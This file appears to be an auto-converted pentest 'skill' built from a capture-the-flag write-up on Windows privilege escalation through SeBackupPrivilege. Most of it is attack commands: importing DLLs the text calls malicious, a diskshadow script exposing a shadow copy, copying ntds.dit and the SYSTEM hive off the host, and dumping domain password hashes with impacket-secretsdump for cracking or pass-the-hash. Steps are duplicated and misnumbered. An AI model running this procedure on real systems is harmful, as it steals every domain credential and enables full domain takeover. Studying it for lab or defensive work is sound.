---
id: challenge-windows-privesc-with-sebackupprivilege-04c4fb
name: windows privesc with sebackupprivilege
description: First check if the current user has SeBackupPrivilege in the privilege information. If so, we can read arbitrary files on the system include administrator's files, SAML file, SYSTEM registry file, etc.
category: pwn
triggers: [windows privesc with sebackupprivilege, general, unknown, windows, privesc, sebackupprivilege]
tools: [file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-3e37964c4982
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# windows privesc with sebackupprivilege

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-3e37964c4982.json` (`TECH-C3EB978E21003529`)
**Source validation:** `imported`

## When to use

- windows privesc with sebackupprivilege
- general
- Unknown

## Steps

### 1. Investigation

First check if the current user has SeBackupPrivilege in the privilege information. If so, we can read arbitrary files on the system include administrator's files, SAML file, SYSTEM registry file, etc.

```bash
whoami /all
```

### 2. 1. Download & Upload Malicious DLLs

In local machine, download malicious dlls from here

```bash
# If powershell,
Invoke-WebRequest -Uri http://{target_ip}:8000/SeBackupPrivilegeUtils.dll -OutFile .\SeBackupPrivilegeUtils.dll
Invoke-WebRequest -Uri http://{target_ip}:8000/SeBackupPrivilegeCmdLets.dll -OutFile .\SeBackupPrivilegeCmdLets.dll
# If winrm,
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll

Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll

Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

### 3. 1. Create a Payload and Transfer It

Create "diskshadow.txt" in local machine. It referes to this. Upload this file to remote machine.

```bash
set metadata C:\tmp\tmp.cabs
set context persistent nowriters
add volume c: alias someAlias
create
expose %someAlias% h:
```

### 4. 1. Create a Payload and Transfer It (command 2)

Create "diskshadow.txt" in local machine. It referes to this. Upload this file to remote machine.

```bash
# If powershell,
Invoke-WebRequest -Uri http://{target_ip}:8000/diskshadow.txt -OutFile .\diskshadow.txt
# If winrm,
upload diskshadow.txt
```

### 5. 2. Execute DiskShadow.Exe

Then execute diskshadow.exe.

```bash
# /s: Specify the script file
diskshadow.exe /s .\diskshadow.txt
```

### 6. 3. Upload Malicious DLL

We can download two dll files from here.

```bash
# If powershell,
Invoke-WebRequest -Uri http://{target_ip}:8000/SeBackupPrivilegeUtils.dll -OutFile .\SeBackupPrivilegeUtils.dll
Invoke-WebRequest -Uri http://{target_ip}:8000/SeBackupPrivilegeCmdLets.dll -OutFile .\SeBackupPrivilegeCmdLets.dll
# If winrm
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll

Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll

Copy-FileSeBackupPrivilege h:\windows\ntds\ntds.dit c:\tmp\ntds.dit -overwrite

reg save HKLM\SYSTEM c:\tmp\system

download ntds.dit
download system
```

### 7. 4. Dump Password Hashes

Now we have two files (ntds.dit and system) in local machine. We can dump password hashes using the files. After that, crack the hashes or use them for pass-the-hash.

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

## Placeholders to review

`HKLM`, `SYSTEM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
